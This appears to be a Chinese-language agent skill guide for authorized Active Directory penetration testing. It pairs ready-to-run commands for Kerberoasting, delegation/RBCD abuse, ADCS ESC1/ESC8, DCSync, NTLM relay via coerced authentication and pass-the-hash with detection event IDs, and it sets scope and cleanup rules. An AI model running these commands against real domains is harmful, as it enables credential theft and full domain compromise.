---
name: ad-internal-path
description: 拿到域内低权凭据后规划可证攻击路径时加载：Kerberoast/AS-REP、委派与 S4U、ADCS ESC1-ESC8、DACL 滥用与 DCSync、强制认证与 NTLM relay、PtH 横向，每一步同时给出检测事件 ID 与判定标准。
license: MIT
---

# 内网 AD 可证路径

从「一枚能用但没权限的域账号」出发，把可能的提权路径排成有先决条件的链：侦察定对象 → Kerberos 取票据 → 委派/ADCS 换身份 → DACL 改权限 → 拿到域控。每条链都要过两关：**技术上能不能打通**，以及**有没有留下可被检测的证据**（后者决定这条链在真实环境里还剩多少价值）。

## 1. 适用与前置

- 已有至少一个域账号（`USER:PASS` 或 `USER` + `NTHASH`），或已获得机器账号；`DOMAIN`、`DC`（域控 IP/FQDN）、`TARGET`（目标主机）、`SUBNET`（内网段）已知。
- 工具：`nxc`（netexec，旧名 crackmapexec）、`impacket-*` 全套、`certipy`、`hashcat`、`bloodhound-python`、`evil-winrm`。
- 时间同步：Kerberos 偏差超过 5 分钟直接失败，先 `sudo ntpdate DC` 或对时。
- 先固定一个低权基线：`nxc smb DC -u USER -p PASS -d DOMAIN`，确认凭据有效再谈路径。

## 2. 步骤

### 2.1 初始侦察

```bash
nltest /dsgetdc:DOMAIN                 # 定位 DC（Windows 侧）
nltest /dclist:DOMAIN; nltest /domain_trusts /all_trusts /v
# DNS 面：区域传送、ADIDNS 记录里的主机与服务发现
dig @DC DOMAIN AXFR +noall +answer
nxc smb DC -u USER -p PASS -d DOMAIN --dns-server DC
adidnsdump -u 'DOMAIN\USER' -p PASS DC --print-zones
nxc smb DC -u USER -p PASS -d DOMAIN --users --groups --shares --pass-pol
# SPN 清单：Kerberoastable 候选
nxc ldap DC -u USER -p PASS -d DOMAIN --query "(servicePrincipalName=*)" sAMAccountName servicePrincipalName
# 不需要预认证的账号（AS-REP 候选）
nxc ldap DC -u USER -p PASS -d DOMAIN --query "(userAccountControl:1.2.840.113556.1.4.803:=4194304)" sAMAccountName
# BloodHound 采集：集合口径决定后续能查到哪些边
nxc ldap DC -u USER -p PASS -d DOMAIN --bloodhound --collection All --dns-server DC
bloodhound-python -u USER -p PASS -ns DC -d DOMAIN -c All
```

采集口径必须写清：`--collection All` 含 Group/LocalAdmin/Session/Trusts/ACL/ObjectProps/RDP/DCOM/PSRemote/LoggedOn/Container。缺 `ACL` 就没有 DACL 边，缺 `Session` 就没有会话边——「BloodHound 里没看到路径」经常是采集不全，不是真没路径。

**检测**：DC 上 4662（目录服务访问）大量读取；1644（低效 LDAP 查询，需开 Field Engineering 诊断）常在自动化枚举时触发；2889（弱 LDAP 绑定/未签名 SASL）。Sigma 思路：同一源 IP 在短时间内对 389/636 发起高频查询且无对应写操作。

### 2.2 Kerberos 票据

```bash
# Kerberoast：先要 TGS，再离线爆破（etype 23 → hashcat 13100）
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash WORDLIST -r rules/best64.rule
# AS-REP roast（etype 23 → hashcat 18200）
impacket-GetNPUsers DOMAIN/USER:PASS -dc-ip DC -request -outputfile asrep.hash
hashcat -m 18200 asrep.hash WORDLIST
# 拿到口令后回验并定位权限
nxc smb SUBNET -u FOUND_USER -p FOUND_PASS -d DOMAIN --continue-on-success
```

Kerberoast 只对「有 SPN 且服务账号口令可破」的账号有效；托管服务账号（gMSA，`msDS-GroupMSN` 非空）口令 240 字符随机，爆破无意义，直接跳过。AS-REP 只对 `DONT_REQ_PREAUTH`（0x400000）成立的账号有效。

**检测**：4769 且 `Ticket Encryption Type = 0x17`（RC4）、`Service Name` 非 `krbtgt`、来源集中；4768 且 `Pre-Authentication Type = 0`（AS-REP）。Sigma 思路：5 分钟内同一 `IpAddress` 对多个不同 `ServiceName` 请求 0x17 票据；单账号高频 4771 提示喷洒。

### 2.3 委派与 S4U

```bash
impacket-findDelegation DOMAIN/USER:PASS -dc-ip DC
# 无约束委派：拿到该主机本地管理员后从内存取票据，再 PtT
impacket-getST -spn HOST/TARGET.DOMAIN -impersonate administrator DOMAIN/SVC:PASS -dc-ip DC
# 约束委派 / 协议转换（S4U2Self + S4U2Proxy）
export KRB5CCNAME=administrator@HOST_TARGET.DOMAIN@DOMAIN.ccache
impacket-secretsdump -k -no-pass TARGET.DOMAIN
# RBCD：需要目标对象写权限 + 一个可控的机器账号
impacket-addcomputer DOMAIN/USER:PASS -dc-ip DC -computer-name 'EVIL$' -computer-pass 'Passw0rd!'
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write DOMAIN/USER:PASS -dc-ip DC
impacket-getST -spn cifs/TARGET.DOMAIN -impersonate administrator DOMAIN/'EVIL$':'Passw0rd!' -dc-ip DC
```

判定条件分开看：无约束委派 = 目标计算机对象 `userAccountControl` 含 `TRUSTED_FOR_DELEGATION (0x80000)`；约束委派 = `msDS-AllowedToDelegateTo` 非空，且若要免密模拟还需 `TRUSTED_TO_AUTH_FOR_DELEGATION (0x1000000)`；RBCD = 目标对象 `msDS-AllowedToActOnBehalfOfOtherIdentity` 可写。

**检测**：4769 的 `Transited Services` 字段非空（S4U2Proxy 的直接指纹）；4768 与 4769 在数秒内成对出现且来源不是 DC；4742（计算机账号被修改，RBCD 写入落在这一步）；5136 且属性为 `msDS-AllowedToActOnBehalfOfOtherIdentity`（需开目录服务更改审计）。

### 2.4 ADCS

```bash
certipy find -u USER@DOMAIN -p PASS -dc-ip DC -vulnerable -stdout
# ESC1：模板允许自带 SAN + 可注册 + 客户端认证 EKU
certipy req -u USER@DOMAIN -p PASS -ca CA-NAME -template TEMPLATE -upn administrator@DOMAIN -dc-ip DC
certipy auth -pfx administrator.pfx -dc-ip DC
# ESC8：把强制认证引到 CA 的 HTTP 注册端点
certipy relay -ca CA_IP -template DomainController
impacket-ntlmrelayx -t http://CA_IP/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

ESC1–ESC8 的逐条判定条件（模板 ACL、EKU、CA 注册表标志）见 `${SKILL_DIR}/references/adcs-esc-table.md`。核心是三个字段：模板的 `msPKI-Certificate-Name-Flag`（是否 `ENROLLEE_SUPPLIES_SUBJECT`）、`pKIExtendedKeyUsage`（是否含客户端认证或 Any Purpose）、以及模板对象的 ACL（谁能 Enroll、谁能写模板）。

**检测**：CA 上 4886（收到请求）/4887（已颁发）/4888（拒绝）；请求属性里出现 `SAN:` 且申请者是普通用户；4899/4900（模板或其安全描述符被加载/修改）。ESC8 在 CA 的 IIS 日志里表现为对 `/certsrv/certfnsh.asp` 的 POST，随后 4887 颁发。Sigma 思路：4887 由非管理员、非机器账号触发且请求含 `SAN:`；同一来源短时间内大量 `certfnsh` 请求。

### 2.5 DACL 滥用

```bash
# 枚举当前账号对哪些对象有写权限（BloodHound 的 ACL 边，或原生描述符）
nxc ldap DC -u USER -p PASS -d DOMAIN --query "(objectClass=user)" nTSecurityDescriptor
# WriteDACL：给自己加 FullControl
impacket-dacledit -action write -rights FullControl -principal USER -target TARGET_USER DOMAIN/USER:PASS -dc-ip DC
# ForceChangePassword
net rpc password TARGET_USER -U 'DOMAIN/USER%PASS' -S DC
# DCSync：需要 DS-Replication-Get-Changes 与 -All
impacket-secretsdump DOMAIN/USER:PASS@DC -just-dc-ntlm -dc-ip DC
```

权限名与可利用性是一一对应的：`GenericAll`/`GenericWrite` 在用户对象上等于可改属性（含 `servicePrincipalName` 做定向 Kerberoast）；`WriteDACL` 等于可自授任意权限；`WriteOwner` 等于先改所有者再改 DACL；`ForceChangePassword` 等于直接重置；`DCSync` 需要 `DS-Replication-Get-Changes`、`DS-Replication-Get-Changes-All`、`DS-Replication-Get-Changes-In-Filtered-Set` 三项同时具备。

**检测**：4662 且 `Properties` 含复制权限 GUID（`1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`、`1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`、`89e95b76-444d-4c62-991a-0facbeda640c`），主体不是 DC 机器账号；4724（重置他人密码）；5136 且属性为 `nTSecurityDescriptor`；4738（用户对象被修改）。Sigma 思路：4662 出现复制 GUID 且 `SubjectUserName` 不以 `$` 结尾。

### 2.6 强制认证与 relay

```bash
# 先确认目标是否签 SMB（不签才能中继）
nxc smb SUBNET --gen-relay-list relay.txt
# 强制认证：让 DC/服务器主动来连我们
impacket-PetitPotam -u USER -p PASS -d DOMAIN TARGET_IP DC_IP
printerbug.py 'DOMAIN/USER:PASS'@TARGET_IP DC_IP
coercer coerce -u USER -p PASS -d DOMAIN -l TARGET_IP --target DC_IP
# 中继到 SMB / LDAP / ADCS
impacket-ntlmrelayx -tf relay.txt -smb2support -socks
impacket-ntlmrelayx -t ldaps://DC --escalate-user USER -smb2support
```

成败取决于三件事：目标是否禁用 SMB 签名（`nxc smb` 的 `signing:False`）、中继终点是否允许 NTLM、以及被强制方是不是高价值账号（机器账号可换 RBCD，域控机器账号可换 ADCS 证书再 DCSync）。

**检测**：被强制主机上 5156/5158（出站连接）指向非预期主机；中继终点 4624 类型 3 且 `Authentication Package: NTLM`、来源工作站名与实际不符；4625 大量失败提示中继终点不接受该认证。Sigma 思路：域控机器账号在非维护时段向普通工作站发起 SMB/RPC 出站连接。

### 2.7 横向

```bash
# PtH / PtT
nxc smb TARGET -u USER -H NTHASH -x whoami
nxc winrm TARGET -u USER -H NTHASH -X 'whoami /priv'
impacket-wmiexec DOMAIN/USER@TARGET -hashes :NTHASH
impacket-psexec DOMAIN/USER@TARGET -hashes :NTHASH
impacket-atexec DOMAIN/USER@TARGET 'whoami' -hashes :NTHASH
evil-winrm -i TARGET -u USER -H NTHASH
export KRB5CCNAME=USER.ccache && impacket-psexec -k -no-pass TARGET.DOMAIN
```

按「落地痕迹」排序选择：WinRM/WMI 只起进程，psexec 会装服务并落二进制，atexec 用计划任务。优先用痕迹小的，且每条都记下实际执行的命令。

**检测**：4624 类型 3 且 `Logon Process: NtLmSsp`、`Key Length: 0`（无会话密钥，PtH 的强指纹）；4648（显式凭据登录）；7045/4697（新服务安装，psexec 指纹）；4688 中 `WmiPrvSE.exe` 或 `wsmprovhost.exe` 派生子进程；5140/5145（共享访问）。Sigma 思路：4624 类型 3 + NTLM + KeyLength 0，且短时间内跨多台主机。

## 3. 判定标准

| 路径 | 算证明 | 算误报 |
|---|---|---|
| Kerberoast | 破出明文并成功 `nxc smb` 登录，或票据可用于目标服务 | 只拿到票据但口令破不出、且账号是 gMSA |
| AS-REP | 同上，且账号 `DONT_REQ_PREAUTH` 确认成立 | 枚举脚本把普通账号也算进来 |
| 委派 | 用换到的票据实际读到目标资源（`secretsdump`/`cifs` 列目录） | 只看到 `TRUSTED_FOR_DELEGATION` 但没有落地到该主机的管理员权限 |
| ADCS | `certipy auth` 拿到 TGT 且能 `secretsdump` | 模板可注册但 EKU 不含客户端认证；或强证书绑定补丁已阻断 |
| DACL | 改完之后目标权限实际生效（能读、能重置、能 DCSync） | 只在 BloodHound 里有边，实际被 AdminSDHolder 或 SDPROP 回收 |
| 强制认证 | 中继终点拿到有效会话或证书 | 强制成功但目标签 SMB / 禁 NTLM / 中继终点要求签名 |
| 横向 | 目标上执行命令并回显 | 只有 445/5985 开放，认证失败 |

「有权限」与「能利用」之间永远差一步实测；报告里两者分开写。

## 4. 变体

- **Kerberos 被限**：改走 NTLM 中继、LDAP 签名缺失时的 LDAP 写、以及 `nxc ldap --query` 直读属性。
- **ADCS 被加固**：转 ESC5（PKI 对象 ACL）、ESC7（CA 上 ManageCA/ManageCertificates）、或直接打 CA 主机的本地管理员。
- **SMB 全签**：中继改投 LDAP/LDAPS（配合 `--escalate-user`）或 HTTP 型 ADCS 端点。
- **无约束委派拿不到本地管理员**：改用 PrinterBug 强制该主机认证到我们，再从其缓存票据取 TGT。
- **口令策略严格**：放弃爆破，转 AS-REP + 定向 Kerberoast（只挑弱口令服务账号）+ 找配置文件里的凭据。

## 5. 证据与产出

每条链落六项：起点账号与权限、执行的完整命令、原始回显、拿到的新身份（TGT/证书/hash，打码保留指纹）、链路每一步的前置条件是否成立、以及对应的事件 ID 是否在目标侧可见（能查就查，不能查写「未验证」）。链路图用 `A --(Edge)--> B` 形式，边上标技术名与事件 ID，便于复核。技术→前提→命令→事件 ID 的完整对照见 `${SKILL_DIR}/references/ad-path-matrix.md`。

## 6. 边界

只在任务已登记的授权范围内动作，域、主机、账号以资产表为准。破坏性验证保持最小可逆：DACL 修改前先导出原描述符并记录回滚命令；新建机器账号、模板请求、服务安装都要在证据里留下清理步骤；不在生产域控上做 `secretsdump` 全量导出之外的写操作，不修改域策略与 AdminSDHolder。

## 7. 参考

- `${SKILL_DIR}/references/ad-path-matrix.md` — 技术 → 前提 → 命令 → 事件 ID 全表
- `${SKILL_DIR}/references/adcs-esc-table.md` — ESC1–ESC8 逐条判定条件

### 延伸阅读（仅链接）

- https://github.com/swisskyrepo/InternalAllTheThings
- https://github.com/infosecn1nja/AD-Attack-Defense
- https://gtfobins.github.io/
